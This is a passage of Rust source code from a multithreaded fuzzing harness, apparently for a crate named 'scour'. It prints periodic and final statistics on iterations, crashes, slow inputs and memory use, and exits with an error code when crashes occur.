                        let (max_dt, max_len) = *slowest.lock().unwrap();
                        eprintln!(
                            "[fuzz +{:.0}m] iters={} ({:.0} exec/s), crashes={}, slow={}, slowest={:.1}ms (len={}), {}",
                            el / 60.0,
                            iters.load(Ordering::Relaxed),
                            iters.load(Ordering::Relaxed) as f64 / el,
                            crashes.load(Ordering::Relaxed),
                            slow_count.load(Ordering::Relaxed),
                            max_dt.as_secs_f64() * 1000.0,
                            max_len,
                            scour::memstats()
                        );
                        next_heartbeat = Instant::now() + Duration::from_secs(300);
                    }
                }
                let _ = std::fs::remove_file(&scdb_tmp);
            });
        }
    });

    let total = iters.load(Ordering::Relaxed);
    let total_crashes = crashes.load(Ordering::Relaxed);
    let total_slow = slow_count.load(Ordering::Relaxed);
    let (max_dt, max_len) = *slowest.lock().unwrap();
    eprintln!(
        "\n=== FUZZ SUMMARY ===\nIterations: {total} ({:.0} exec/s across {threads} threads)\nCrashes/panics: {total_crashes}\nSlow (>250ms): {total_slow} (slowest: {:.2}ms, len={max_len})\nMemory: {}",
        total as f64 / secs.max(1) as f64,
        max_dt.as_secs_f64() * 1000.0,
        scour::memstats()
    );
    if total_crashes > 0 {
        std::process::exit(1);
    }
}
